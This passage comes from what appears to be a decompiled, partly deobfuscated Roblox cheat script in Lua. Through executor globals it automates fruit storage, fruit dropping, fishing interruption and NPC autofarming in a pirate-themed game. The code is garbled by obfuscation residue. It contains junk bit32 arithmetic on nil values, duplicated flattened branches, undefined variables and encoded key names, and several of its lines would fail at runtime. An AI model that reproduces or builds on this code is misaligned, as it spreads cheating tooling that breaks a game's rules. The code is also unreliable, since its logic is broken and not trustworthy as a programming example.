						state = 166
					end
				else
					state = 166
				end
			elseif state == 395 then
				chooseNextState17()
			end
		end
	end
end)(r176, r22, r69, r70, r135, r130, r155, r14, r157, r159, r73, r170, r154, r12, 0, r8, r13, r153, "E", endFishingSession, r18, r48, r171, describeReply, r17)
r2_351(r3_182)
local r2_352 = (function(upv2, upv3, upv4, upv5, upv6, upv7)
	return function(r36)
		getgenv().AutoStoreRate = getgenv().AutoStoreRate or 5
		getgenv().FruitStoreFailMax = getgenv().FruitStoreFailMax or 5
		getgenv().FruitsStored = getgenv().FruitsStored or 0
		getgenv().StoreFishingWait = getgenv().StoreFishingWait or 20
		getgenv().FruitStoreSettle = getgenv().FruitStoreSettle or 0.4
		getgenv().FruitHoldMax = getgenv().FruitHoldMax or 30
		local r1_6 = getgenv()
		local r3_6 = getgenv().DropFruitCooldown
		local r800002
		if not r3_6 then
			r800002 = bit32.band(r800002, r36) + 537924656
			r3_6 = 1
		end
		while true do
			r1_6.DropFruitCooldown = r3_6
			getgenv().DropFruitMaxTries = getgenv().DropFruitMaxTries or 3
			r1_6 = getgenv()
			if r36 + 381354471 == 457956025 then
				r800002 = bit32.band(r800002, r36) + 537924656
				r3_6 = 1
				continue
			end
			break
		end
		r1_6.DropUnlistedGap = getgenv().DropUnlistedGap or 1
		getgenv().FruitPassMax = getgenv().FruitPassMax or 25
		getgenv().FruitPasses = getgenv().FruitPasses or 0
		local r1_10 = getgenv()
		local r4_2 = getgenv()
		while true do
			r1_10.FruitWatch = r4_2.FruitWatch ~= false
			local r1_11 = getgenv()
			r4_2 = getgenv
			r1_11.FruitNudges = r4_2().FruitNudges or 0
			r1_10 = r36 + 193085880 ~= 107128377
			if not r1_10 then
				continue
			end
			break
		end
		getgenv().FruitRetryOnPickup = getgenv().FruitRetryOnPickup ~= false
		getgenv().FruitPickupRetries = tonumber(getgenv().FruitPickupRetries) or 0
		getgenv().FruitGiveUpsCleared = getgenv().FruitGiveUpsCleared or 0
		local r1_14 = setmetatable({}, { __mode = "k" })
		local r4_4 = {}
		local r6 = {}
		local r7 = {}
		local r8 = {}
		local r9 = nil
		local r10 = 0
		local r11 = function()
			local s2 = getgenv().AutoStoreFruit == true
			if s2 then
				return s2
			end
			return getgenv().DropUnlistedFruit == true
		end
		local r12 = function(arg1)
			local s2 = r7[arg1]
			if s2 then
				local s4 = s2.count
				local dropFruitMaxTries = getgenv().DropFruitMaxTries
				if dropFruitMaxTries then
					if dropFruitMaxTries <= s4 then
						return false
					end
				elseif 3 <= s4 then
					return false
				end
				return (tick() - s2.at) > (getgenv().DropFruitCooldown or 1)
			end
			return true
		end
		local r15 = function(arg1)
			local s2 = r8[arg1]
			if s2 then
				return tick() - s2 > (getgenv().DropUnlistedGap or 1)
			end
			return true
		end
		local r16 = function()
			if r9 and tick() - r10 < 30 then
				return r9
			end
			local s4 = getgenv().BuildFruitNameSet()
			local s6 = tick()
			r9 = s4
			r10 = s6
			return r9
		end
		local r17 = function(s16)
			local s8 = upv2(s16.Name)
			if s8 then
				local s2 = r16
				local s3 = r16()
				if s3[s16.Name] or s3[s8] then
					local s3_1 = getgenv
					if s2 then
						if s3_1().StoreAllFruit then
							return true, s8
						end
						for _, s4 in ipairs((upv3(getgenv().SelectedFruitToStore or {}))) do
							local s5 = upv2(s4)
							if s5 and string.lower(s5) == string.lower(s8) then
								return true, s8
							end
						end
						return false, s8
					end
				end
				return false, nil
			end
			return false, nil
		end
		local r18 = function()
			local character = upv4.Character
			local backpack = upv4:FindFirstChildOfClass("Backpack")
			local s17 = getgenv().FruitStoreFailMax or 1
			local s6 = {}
			if character then
				table.insert(s6, character)
				if backpack then
					table.insert(s6, backpack)
				end
			elseif backpack then
				table.insert(s6, backpack)
			end
			for _, s3_1 in ipairs(s6) do
				for _, s7_1 in ipairs(s3_1:GetChildren()) do
					if not (s7_1:IsA("Tool")) then continue end
					local s9_1, s10 = r17(s7_1)
					local s15 = s10
					local s19, s10_1
					local function checkStoreFruit()
						if not (getgenv().AutoStoreFruit) then return end
						s10_1 = r1_14[s7_1]
						s10_1 = s10_1 or 0
						if not (s10_1 >= s17) and r4_4[s19] ~= true then
							return 3, s7_1, s15, false, false
						end
						if getgenv().DropFruitOnFail and r12(s19) then
							return 3, s7_1, s15, true, false
						end
						return 2
					end
					if s15 then
						s19 = string.lower(s15)
					else
						s19 = s15
					end
					if s9_1 then
						local exitBranch, v1, v2, v3, v4 = checkStoreFruit()
						if exitBranch == 2 then
							continue
						elseif exitBranch == 3 then
							return v1, v2, v3, v4
						end
					end
					if s15 and not s9_1 and getgenv().DropUnlistedFruit and r15(s19) then
						return s7_1, s15, true, true
					end
				end
			end
			return nil
		end
		local r19 = function(s23, s24)
			local name = s23.Name
			local character = upv4.Character
			if character then
				local humanoid = character:FindFirstChildOfClass("Humanoid")
				if not humanoid then
					return false
				end
				local s10 = getgenv().IsFishing == true
				local s800002
				if not s10 then
					s10 = getgenv().FishingBusy == true
					s800002 = bit32.bor(nil, nil) + 4226211827
					s10 = s10 or upv5 ~= nil and upv5.Enabled == true
				end
				local events = upv6:FindFirstChild("Events")
				local s12
				if events then
					s12 = events:FindFirstChild("FruitStorage")
				else
					s12 = events
				end
				if not s12 then
					return false
				end
				local s4_1, s800001, s1, s2_2, s3, s1_1, s4_2, s14, backpack, parent, s4_4, s1_8, s2_5, s6_1, s3_5, s2_6, s3_6, s2_7
				if getgenv().FruitEquipBeforeStore ~= false then
					local s4 = s23.Parent == character
					local s2_1 = tonumber(getgenv().FruitEquipTries) or 3
					local loopExit, s3_1, s3_3, s13_1, s1_9, s1_7, s1_4, s2_4
					local function invokeServer()
						s4_1 = function()
							return s12:InvokeServer(true)
						end
						s800001 = nil // s800002
						s1, s2_2 = pcall(s4_1)
						s3 = s1
						s1_1 = getgenv().FruitAfterWait or 0.1
						if 0 < s1_1 then
							task.wait(s1_1)
						end
						s4_2 = false
						if getgenv().FruitEquipBeforeStore ~= s4_2 then
							s14 = function()
								humanoid:UnequipTools()
							end
							pcall(s14)
						end
						backpack = upv4:FindFirstChildOfClass("Backpack")
						parent = s23.Parent
						s4_4 = parent ~= nil and (parent == character or backpack ~= nil and parent == backpack)
						s1_7 = string.lower
						s24 = s24 or name
						s1_8 = s1_7(s24)
						if s3 and not (s2_2 ~= true and s4_4) then
							r1_14[s23] = nil
							r6[s1_8] = nil
							r4_4[s1_8] = nil
							r7[s1_8] = nil
							s2_5 = getgenv()
							s6_1 = getgenv().FruitsStored
							s6_1 = s6_1 or 0
							s2_5.FruitsStored = s6_1 + 1
							return true
						end
						if s10 or getgenv().IsFishing or getgenv().FishingBusy then
							s1_8 = getgenv()
							s3_5 = getgenv().FruitStoreWhileFishing
							s3_5 = s3_5 or 0
							s1_8.FruitStoreWhileFishing = s3_5 + 1
							return false
						end
						if upv5 ~= nil then
							if upv5.Enabled == true then
								s1_8 = getgenv()
								s3_5 = getgenv().FruitStoreWhileFishing
								s3_5 = s3_5 or 0
								s1_8.FruitStoreWhileFishing = s3_5 + 1
								return false
							end
							if not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
								s2_6 = r1_14[s23] or 0
								s3_6 = s2_6 + 1
								r1_14[s23] = s3_6
								s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
								if s2_6 then
									if s3_5 then
										r4_4[s1_8] = true
										return false
									end
									return false
								end
								s3_5 = s3_5 or 0
								s1_8.FruitStoreWhileFishing = s3_5 + 1
								return false
							end
						elseif not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
							s2_6 = r1_14[s23] or 0
							s3_6 = s2_6 + 1
							r1_14[s23] = s3_6
							s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
							if s2_6 then
								if s3_5 then
									r4_4[s1_8] = true
									return false
								end
								return false
							end
							s3_5 = s3_5 or 0
							s1_8.FruitStoreWhileFishing = s3_5 + 1
							return false
						end
						s2_7 = r1_14
						bit32.band(s800001, 224320091)
						s2_7[s23] = nil
						r4_4[s1_8] = true
						return false
					end
					local function invokeServer2()
						while true do
							if s4 then
								s4_1 = function()
									return s12:InvokeServer(true)
								end
								s800001 = nil // s800002
								s1, s2_2 = pcall(s4_1)
								s3 = s1
								s1_1 = getgenv().FruitAfterWait or 0.1
								if 0 < s1_1 then
									task.wait(s1_1)
								end
								s4_2 = false
								if getgenv().FruitEquipBeforeStore ~= s4_2 then
									s14 = function()
										humanoid:UnequipTools()
									end
									pcall(s14)
								end
								backpack = upv4:FindFirstChildOfClass("Backpack")
								parent = s23.Parent
								s4_4 = parent ~= nil and (parent == character or backpack ~= nil and parent == backpack)
								s1_7 = string.lower
								s24 = s24 or name
								s1_8 = s1_7(s24)
								if s3 and not (s2_2 ~= true and s4_4) then
									r1_14[s23] = nil
									r6[s1_8] = nil
									r4_4[s1_8] = nil
									r7[s1_8] = nil
									s2_5 = getgenv()
									s6_1 = getgenv().FruitsStored
									s6_1 = s6_1 or 0
									s2_5.FruitsStored = s6_1 + 1
									return true
								end
								if s10 or getgenv().IsFishing or getgenv().FishingBusy then
									s1_8 = getgenv()
									s3_5 = getgenv().FruitStoreWhileFishing
									s3_5 = s3_5 or 0
									s1_8.FruitStoreWhileFishing = s3_5 + 1
									return false
								end
								if upv5 ~= nil then
									if upv5.Enabled == true then
										s1_8 = getgenv()
										s3_5 = getgenv().FruitStoreWhileFishing
										s3_5 = s3_5 or 0
										s1_8.FruitStoreWhileFishing = s3_5 + 1
										return false
									end
									if not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
										s2_6 = r1_14[s23] or 0
										s3_6 = s2_6 + 1
										r1_14[s23] = s3_6
										s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
										if s2_6 then
											if s3_5 then
												r4_4[s1_8] = true
												return false
											end
											return false
										end
										s3_5 = s3_5 or 0
										s1_8.FruitStoreWhileFishing = s3_5 + 1
										return false
									end
								elseif not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
									s2_6 = r1_14[s23] or 0
									s3_6 = s2_6 + 1
									r1_14[s23] = s3_6
									s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
									if s2_6 then
										if s3_5 then
											r4_4[s1_8] = true
											return false
										end
										return false
									end
									s3_5 = s3_5 or 0
									s1_8.FruitStoreWhileFishing = s3_5 + 1
									return false
								end
								s2_7 = r1_14
								bit32.band(s800001, 224320091)
								s2_7[s23] = nil
								r4_4[s1_8] = true
								return false
							end
							s3_1 = function()
								humanoid:UnequipTools()
							end
							pcall(s3_1)
							s3_3 = tick() + (getgenv().FruitUnequipWait or 0.15)
							while character:FindFirstChildOfClass("Tool") and tick() < s3_3 do
								task.wait()
							end
							s13_1 = function()
								humanoid:EquipTool(s23)
							end
							pcall(s13_1)
							s1_9 = tick() + (getgenv().FruitEquipWait or 0.6)
							while s23.Parent ~= character and tick() < s1_9 do
								task.wait()
							end
							s4 = s23.Parent == character
							if R_1 <= 0 then
								if v_1 >= q_1 then
									continue
								end
							elseif v_1 <= q_1 then
								continue
							end
							break
						end
						if s4 then
							s4_1 = function()
								return s12:InvokeServer(true)
							end
							s800001 = nil // s800002
							s1, s2_2 = pcall(s4_1)
							s3 = s1
							s1_1 = getgenv().FruitAfterWait or 0.1
							if 0 < s1_1 then
								task.wait(s1_1)
							end
							s4_2 = false
							if getgenv().FruitEquipBeforeStore ~= s4_2 then
								s14 = function()
									humanoid:UnequipTools()
								end
								pcall(s14)
							end
							backpack = upv4:FindFirstChildOfClass("Backpack")
							parent = s23.Parent
							s4_4 = parent ~= nil and (parent == character or backpack ~= nil and parent == backpack)
							s1_7 = string.lower
							s24 = s24 or name
							s1_8 = s1_7(s24)
							if s3 and not (s2_2 ~= true and s4_4) then
								r1_14[s23] = nil
								r6[s1_8] = nil
								r4_4[s1_8] = nil
								r7[s1_8] = nil
								s2_5 = getgenv()
								s6_1 = getgenv().FruitsStored
								s6_1 = s6_1 or 0
								s2_5.FruitsStored = s6_1 + 1
								return true
							end
							if s10 or getgenv().IsFishing or getgenv().FishingBusy then
								s1_8 = getgenv()
								s3_5 = getgenv().FruitStoreWhileFishing
								s3_5 = s3_5 or 0
								s1_8.FruitStoreWhileFishing = s3_5 + 1
								return false
							end
							if upv5 ~= nil then
								if upv5.Enabled == true then
									s1_8 = getgenv()
									s3_5 = getgenv().FruitStoreWhileFishing
									s3_5 = s3_5 or 0
									s1_8.FruitStoreWhileFishing = s3_5 + 1
									return false
								end
								if not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
									s2_6 = r1_14[s23] or 0
									s3_6 = s2_6 + 1
									r1_14[s23] = s3_6
									s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
									if s2_6 then
										if s3_5 then
											r4_4[s1_8] = true
											return false
										end
										return false
									end
									s3_5 = s3_5 or 0
									s1_8.FruitStoreWhileFishing = s3_5 + 1
									return false
								end
							elseif not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
								s2_6 = r1_14[s23] or 0
								s3_6 = s2_6 + 1
								r1_14[s23] = s3_6
								s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
								if s2_6 then
									if s3_5 then
										r4_4[s1_8] = true
										return false
									end
									return false
								end
								s3_5 = s3_5 or 0
								s1_8.FruitStoreWhileFishing = s3_5 + 1
								return false
							end
							s2_7 = r1_14
							bit32.band(s800001, 224320091)
							s2_7[s23] = nil
							r4_4[s1_8] = true
							return false
						end
						if s10 then
							return false
						end
						s1_4 = r1_14
						s2_4 = r1_14[s23] or 0
						s1_4[s23] = s2_4 + 1
						return false
					end
					if 1 <= 0 then
						if 1 >= s2_1 then
							return invokeServer2()
						end
						if s4 then
							return invokeServer()
						end
						if s10 then
							return false
						end
						s1_4 = r1_14
						s2_4 = r1_14[s23] or 0
						s1_4[s23] = s2_4 + 1
						return false
					end
					if 1 <= s2_1 then
						return invokeServer2()
					end
					if s4 then
						return invokeServer()
					end
					if s10 then
						return false
					end
					r1_14[s23] = (r1_14[s23] or 0) + 1
					return false
				end
				s4_1 = function()
					return s12:InvokeServer(true)
				end
				s800001 = nil // s800002
				s1, s2_2 = pcall(s4_1)
				s3 = s1
				s1_1 = getgenv().FruitAfterWait or 0.1
				if 0 < s1_1 then
					task.wait(s1_1)
				end
				s4_2 = false
				if getgenv().FruitEquipBeforeStore ~= s4_2 then
					s14 = function()
						humanoid:UnequipTools()
					end
					pcall(s14)
				end
				backpack = upv4:FindFirstChildOfClass("Backpack")
				parent = s23.Parent
				s4_4 = parent ~= nil and (parent == character or backpack ~= nil and parent == backpack)
				s1_8 = string.lower(s24 or name)
				if s3 and not (s2_2 ~= true and s4_4) then
					r1_14[s23] = nil
					r6[s1_8] = nil
					r4_4[s1_8] = nil
					r7[s1_8] = nil
					s2_5 = getgenv()
					s6_1 = getgenv().FruitsStored
					s2_5.FruitsStored = (s6_1 or 0) + 1
					return true
				end
				if s10 or getgenv().IsFishing or getgenv().FishingBusy then
					s1_8 = getgenv()
					s3_5 = getgenv().FruitStoreWhileFishing
					s3_5 = s3_5 or 0
					s1_8.FruitStoreWhileFishing = s3_5 + 1
					return false
				end
				if upv5 ~= nil then
					if upv5.Enabled == true then
						s1_8 = getgenv()
						s3_5 = getgenv().FruitStoreWhileFishing
						s3_5 = s3_5 or 0
						s1_8.FruitStoreWhileFishing = s3_5 + 1
						return false
					end
					if not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
						s2_6 = r1_14[s23] or 0
						s3_6 = s2_6 + 1
						r1_14[s23] = s3_6
						s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
						if s2_6 then
							if s3_5 then
								r4_4[s1_8] = true
								return false
							end
							return false
						end
						s3_5 = s3_5 or 0
						s1_8.FruitStoreWhileFishing = s3_5 + 1
						return false
					end
				elseif not (s3 and getgenv()["WcdxeBe~ctEcdbeCtedc\127"] ~= false) then
					s2_6 = r1_14[s23] or 0
					s3_6 = s2_6 + 1
					r1_14[s23] = s3_6
					s3_5 = s3_6 >= (getgenv().FruitStoreFailMax or 5)
					if s2_6 then
						if s3_5 then
							r4_4[s1_8] = true
							return false
						end
						return false
					end
					s1_8.FruitStoreWhileFishing = (s3_5 or 0) + 1
					return false
				end
				s2_7 = r1_14
				bit32.band(s800001, 224320091)
				s2_7[s23] = nil
				r4_4[s1_8] = true
				return false
			end
			return false
		end
		local r21 = 49411477
		local r22 = function(s5)
			local character = upv4.Character
			local s12
			if character then
				s12 = character:FindFirstChildOfClass("Humanoid")
			else
				s12 = character
			end
			if not character or not s12 then
				return false
			end
			local backpack = upv4:FindFirstChildOfClass("Backpack")
			local s2 = function(t1)
				local t3 = s5.Parent
				local t5 = t3 ~= nil
				if not (t1 + 500802145 ~= 388817048) then
					bit32.bxor(t1, 1801600515)
				end
				if t5 then
					t5 = t3 == character
					if not t5 then
						t5 = backpack ~= nil
						if t5 then
							return t3 == backpack
						end
					end
				end
				return t5
			end
			if s5.Parent == character then
				pcall(function()
					s12:UnequipTools()
				end)
				local s8_1 = tick() + (getgenv().FruitUnequipWait or 0.15)
				while not (s5.Parent ~= character or not (tick() < s8_1)) do
					task.wait()
				end
			end
			local s13 = nil
			pcall(function()
				local t8 = upv6:FindFirstChild("Events")
				if t8 then
					t8 = t8:FindFirstChild("Tools")
				end
				s13 = t8
			end)
			bit32.band(nil, r21)
			if not s13 then
				return false
			end
			if not getgenv()["3\5\24\0071\5\2\30\3%\18\26\24\3\18#\5\30\18\4"] then
			end
			return "TeleportDistance", "Y"
		end
		r21 = bit32.bxor(49411477, (bit32.bxor(r36, 65587367)))
		local r23 = function(s11, s12, s13)
			local s2_1 = string.lower(s12 or s11.Name)
			if s13 then
				r8[s2_1] = tick()
				return r22(s11)
			end
			r4_4[s2_1] = true
			if getgenv().DropFruitOnFail then
				local s3 = r7[s2_1] or { count = 0, at = 0 }
				local s9 = s3.count + 1
				local s12_1 = tick()
				s3.count = s9
				s3.at = s12_1
				r7[s2_1] = s3
				return r22(s11)
			end
			return false
		end
		local fruitPass = function()
			if r11() then
				if getgenv().StoringFruit then
					return 0
				end
				local s800001 = nil + nil
				local character = upv4.Character
				if character then
					local humanoid = character:FindFirstChildOfClass("Humanoid")
					if humanoid then
						if humanoid.Health <= 0 then
							return 0
						end
						if r18() then
							getgenv().StoringFruit = true
							local s2_1 = getgenv()
							local s4 = getgenv().FruitPasses
							s4 = s4 or 0
							local s800002 = nil + s800001
							s2_1.FruitPasses = s4 + 1
							local s20 = false
							if getgenv().AutoFishing or getgenv().IsFishing or getgenv().FishingBusy then
								getgenv().FruitHold = true
								local s2_2 = tick()
								local s3 = getgenv().StoreFishingWait or 20
								while true do
									task.wait(0.1)
									if getgenv().FruitHoldAck then
										break
									end
									local autoFishing = getgenv().AutoFishing
									local s8 = not autoFishing
									if autoFishing then
										if not (s8 and not getgenv().FishingBusy or s3 < tick() - s2_2 or not r11()) then
											continue
										end
									elseif not (not getgenv().IsFishing and not getgenv().FishingBusy or s3 < tick() - s2_2 or not r11()) then
										continue
									end
									break
								end
								if getgenv().IsFishing or getgenv().FishingBusy then
									getgenv().FruitCutIns = (getgenv().FruitCutIns or 0) + 1
									local s2_5 = pcall
									local endFishingSession = getgenv().EndFishingSession
									local s8_3 = bit32.band(s800001, s800002)
									s2_5(endFishingSession)
									s800001 = s8_3 - 805304302
								end
								task.wait(getgenv().FruitStoreSettle or 0.4)
								s20 = true
							end
							local s22 = 0
							while r11() do
								local s8_2, s9, s10, s11 = r18()
								local s12 = s8_2
								if s12 then
									local character = upv4.Character
									if not (character) then
										break
									end
									local humanoid = character:FindFirstChildOfClass("Humanoid")
									if humanoid and not (humanoid.Health <= 0) and s12.Parent then
										local s2_10, fruitPassMax
										local function updateFruitPassMax()
											s22 += 1
											if s12.Parent ~= nil then
												s2_10 = tick() + (getgenv()[":\14\t\21\8;\19\18\25+\29\21\8"] or 0.5)
												while s12.Parent ~= nil and tick() < s2_10 do
													task.wait()
												end
												if s12.Parent ~= nil then
													return 1
												end
											end
											fruitPassMax = getgenv().FruitPassMax
											if fruitPassMax then
												if not (fruitPassMax <= s22) then
													return 2
												end
											elseif not (s22 >= 25) then
												return 2
											end
										end
										if s10 then
											if pcall(r23, s12, s9, s11) then
												local exitBranch = updateFruitPassMax()
												if exitBranch == 1 then
													break
												elseif exitBranch == 2 then
													continue
												end
											end
										else
											local s10_1, s11_1 = pcall(r19, s12, s9)
											if s10_1 then
												if s11_1 ~= true then
													if not (r4_4[string.lower(s9 or s12.Name)] and s12.Parent ~= nil and not pcall(r23, s12, s9, false)) then
														local exitBranch = updateFruitPassMax()
														if exitBranch == 1 then
															break
														elseif exitBranch == 2 then
															continue
														end
													end
												else
													local exitBranch = updateFruitPassMax()
													if exitBranch == 1 then
														break
													elseif exitBranch == 2 then
														continue
													end
												end
											end
										end
									end
								end
								break
							end
							getgenv().StoringFruit = false
							if s20 then
								getgenv().FruitHold = false
							end
							if 0 < s22 and getgenv().autofarm then
								pcall(upv7)
								return s22
							end
							return s22
						end
						return 0
					end
					return 0
				end
				return 0
			end
			return 0
		end
		getgenv().FruitPass = fruitPass
		local fruitClearGiveUp = function(s21)
			if getgenv().FruitRetryOnPickup ~= false then
				if s21 then
					local s2 = string.lower(s21)
					if r4_4[s2] then
						local s3 = tonumber
						local s4 = getgenv()
						if s2 then
							local s3_1 = s3(s4.FruitPickupRetries) or 0
							local s4_2 = (r6[s2] or 0) + 1
							if s3_1 > 0 and s3_1 < s4_2 then
								return false
							end
							r6[s2] = s4_2
							r4_4[s2] = nil
							r7[s2] = nil
							getgenv().FruitGiveUpsCleared = (getgenv().FruitGiveUpsCleared or 0) + 1
							return true
						end
					end
					return false
				end
				return false
			end
			return false
		end
		getgenv().FruitClearGiveUp = fruitClearGiveUp
		local r26 = {}
		local r27 = function(s5)
			if getgenv().FruitWatch == false then return end
			if r11() then
				if s5 then
					if s5:IsA("Tool") then
						local s2, s3_1 = r17(s5)
						if s3_1 then
							if s2 then
								fruitClearGiveUp(s3_1)
							elseif not getgenv().DropUnlistedFruit then
								return
							end
							if getgenv().StoringFruit then
								return
							end
							local s2_1 = getgenv()
							local fruitNudges = getgenv().FruitNudges
							s2_1.FruitNudges = (fruitNudges or 0) + 1
							task.spawn(fruitPass)
							return
						end
						return
					end
					return
				end
				return
			end
			return
		end
		local r29 = function(s33)
			if s33 then
				table.insert(r26, s33.ChildAdded:Connect(r27))
				return
			end
		end
		local r32 = function()
			for _, s6_1 in ipairs(r26) do
				pcall(function()
					s6_1:Disconnect()
				end)
			end
			r26 = {}
			r29(upv4:FindFirstChildOfClass("Backpack"))
			r29(upv4.Character)
		end
		r32()
		local childAdded = upv4.ChildAdded
		local r34 = function(s14)
			if s14:IsA("Backpack") then
				r29(s14)
				return
			end
		end
		childAdded:Connect(r34)
		upv4.CharacterAdded:Connect(function()
			task.wait(0.2)
			r32()
			task.spawn(fruitPass)
		end)
		task.spawn(function()
			while task.wait(getgenv().AutoStoreRate or 5) do
				fruitPass()
			end
		end)
	end
end)(r26, r73, r22, r69, r130, r16)
r2_352(r3_183)
local r2_353 = function(...)
	local r2_1 = math.max(0, math.floor(r2))
	return string.format("%d:%02d", math.floor(r2_1 / 60), r2_1 % 60)
end
local r3_184 = function(...)
	local character = r22.Character
	if character then
		return character, character:FindFirstChild("HumanoidRootPart"), (character:FindFirstChildOfClass("Humanoid"))
	end
	return character, character, character
end
local r4_222 = (function(upv1, upv2)
	return function(r20)
		local r2
		r2, r2 = upv1()
		if r2 then
			if r20 then
				return math.floor((r2.Position - r20).Magnitude)
			end
			if upv2 then
				return 0
			end
			return
		end
		if upv2 then
			return 0
		end
	end
end)(r3, "DevConsoleWindow")
local r9_36 = (function(upv1)
	return function(r16)
		local nPCs = workspace:FindFirstChild("NPCs")
		local r1_1 = upv1
		local r2, r8 = upv1()
		if nPCs then
			if r8 then
				local r9 = math.huge
				local r2_1
				local r1_2 = not r1_1
				local r11, r3
				if not r1_2 then
					r11 = 0
					r1_2, r2_1, r3 = ipairs(nPCs:GetChildren())
				end
				local r6 = nil
				for _, r3_1 in r1_2, r2_1, r3 do
					if r3_1.Name ~= r16 then continue end
					local humanoid = r3_1:FindFirstChildOfClass("Humanoid")
					local r18_1 = r3_1:FindFirstChild("HumanoidRootPart")
					if not (r18_1) then
						r18_1 = r3_1.PrimaryPart
					end
					if not humanoid then
						continue
					end
					if not (r18_1) then continue end
					if humanoid.Health > 0 then
						r11 += 1
						local magnitude = (r18_1.Position - r8.Position).Magnitude
						if magnitude < r9 then
							r9 = magnitude
							r6 = r3_1
						end
					end
				end
				return r6, math.floor(r9), r11
			end
			return nil
		end
		return nil
	end
end)(r3)
local r10_41 = function(...)
	local child = r130:FindFirstChild("CompassGuider")
	if child then
		return (child:FindFirstChild("Traveling Merchant"))
	end
	return child
end
local r60_3 = {
	Farm = (function(upv2, upv3, upv4, upv5, upv6)
		return function(r19, r20, r21)
			if r19.autofarm then
				local placeId = game.PlaceId
				local r9, r5, r18, r19_1, r20_1, r1_1, r3_1
				local function formatStatus2()
					r5 = "Crazy Wolf"
					if upv5() then
						r18, r19_1, r20_1 = upv6(r5)
						r1_1 = r19_1
						r3_1 = r20_1
						if r18 then
							return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
						end
						return string.format("Lv %d - waiting for %s to spawn", r9, r5)
					end
					return string.format("Lv %d - going to take the quest", r9)
				end
				local function formatStatus3()
					if placeId ~= 3978370137 then
						r5 = "Crazy Wolf"
						if upv5() then
							r18, r19_1, r20_1 = upv6(r5)
							r1_1 = r19_1
							r3_1 = r20_1
							if r18 then
								return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
							end
							return string.format("Lv %d - waiting for %s to spawn", r9, r5)
						end
						return string.format("Lv %d - going to take the quest", r9)
					end
					r5 = "Fishman Karate User"
					if upv5() then
						r18, r19_1, r20_1 = upv6(r5)
						r1_1 = r19_1
						r3_1 = r20_1
						if r18 then
							return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
						end
						return string.format("Lv %d - waiting for %s to spawn", r9, r5)
					end
					return string.format("Lv %d - going to take the quest", r9)
				end
				if placeId ~= 3978370137 then
					if placeId ~= 7465136166 then
						return "only works in First or Second Sea"
					end
					if r21 then
						if 0 < r21.Health then
							if r19.AutoFishing then
								return "paused - Auto Fishing is on"
							end
							if r19.AutoMerchant and upv2() then
								if not r19.AlreadyGoToMerchant then
									return "paused - Auto Merchant is going to the merchant"
								end
								r9 = Level() or 0
								if r19.haki and placeId == 3978370137 and not upv3() then
									if r19.IsOnYetiQuest() then
										return "paused - Auto Haki is doing the Yeti quest"
									end
									if r9 >= 80 and upv4() >= 25000 then
										return "paused - Auto Haki is doing the Yeti quest"
									end
									if placeId ~= 3978370137 or not r20 or not (r20.Position.Y > -500) then
										return formatStatus3()
									end
								elseif placeId ~= 3978370137 or not r20 or not (r20.Position.Y > -500) then
									return formatStatus3()
								end
							else
								r9 = Level()
								if r9 then
									local function formatStatus4()
										r5 = "Fishman Karate User"
										if upv5() then
											r18, r19_1, r20_1 = upv6(r5)
											r1_1 = r19_1
											r3_1 = r20_1
											if r18 then
												return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
											end
											return string.format("Lv %d - waiting for %s to spawn", r9, r5)
										end
										return string.format("Lv %d - going to take the quest", r9)
									end
									if r19.haki and placeId == 3978370137 then
										if not (upv3()) then
											if r19.IsOnYetiQuest() then
												return "paused - Auto Haki is doing the Yeti quest"
											end
											if r9 >= 80 and upv4() >= 25000 then
												return "paused - Auto Haki is doing the Yeti quest"
											end
										end
										if not (r20 and r20.Position.Y > -500) then
											return formatStatus4()
										end
										return string.format("Lv %d - heading to Fishman Island", r9)
									end
									if placeId ~= 3978370137 then
										return formatStatus2()
									end
									if not (r20 and r20.Position.Y > -500) then
										return formatStatus4()
									end
								else
									r9 = 0
									if r19.haki and placeId == 3978370137 and not (upv3() or not r19.IsOnYetiQuest()) then
										return "paused - Auto Haki is doing the Yeti quest"
									end
									if placeId ~= 3978370137 or not r20 or not (r20.Position.Y > -500) then
										return formatStatus3()
									end
								end
								return string.format("Lv %d - heading to Fishman Island", r9)
							end
							return string.format("Lv %d - heading to Fishman Island", r9)
						end
						return "waiting to respawn"
					end
				elseif r21 then
					if 0 < r21.Health then
						if r19.AutoFishing then
							return "paused - Auto Fishing is on"
						end
						if r19.AutoMerchant and upv2() then
							if not r19.AlreadyGoToMerchant then
								return "paused - Auto Merchant is going to the merchant"
							end
							r9 = Level() or 0
							local function formatStatus5()
								if placeId ~= 3978370137 or not r20 or not (r20.Position.Y > -500) then
									if placeId ~= 3978370137 then
										r5 = "Crazy Wolf"
										if upv5() then
											r18, r19_1, r20_1 = upv6(r5)
											r1_1 = r19_1
											r3_1 = r20_1
											if r18 then
												return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
											end
											return string.format("Lv %d - waiting for %s to spawn", r9, r5)
										end
										return string.format("Lv %d - going to take the quest", r9)
									end
									r5 = "Fishman Karate User"
									if upv5() then
										r18, r19_1, r20_1 = upv6(r5)
										r1_1 = r19_1
										r3_1 = r20_1
										if r18 then
											return string.format("Lv %d - fighting %s (%d studs - %d alive)", r9, r5, r1_1, r3_1)
										end
										return string.format("Lv %d - waiting for %s to spawn", r9, r5)
									end
									return string.format("Lv %d - going to take the quest", r9)
								end
								return string.format("Lv %d - heading to Fishman Island", r9)
							end
							if not (r19.haki and placeId == 3978370137 and not upv3()) then
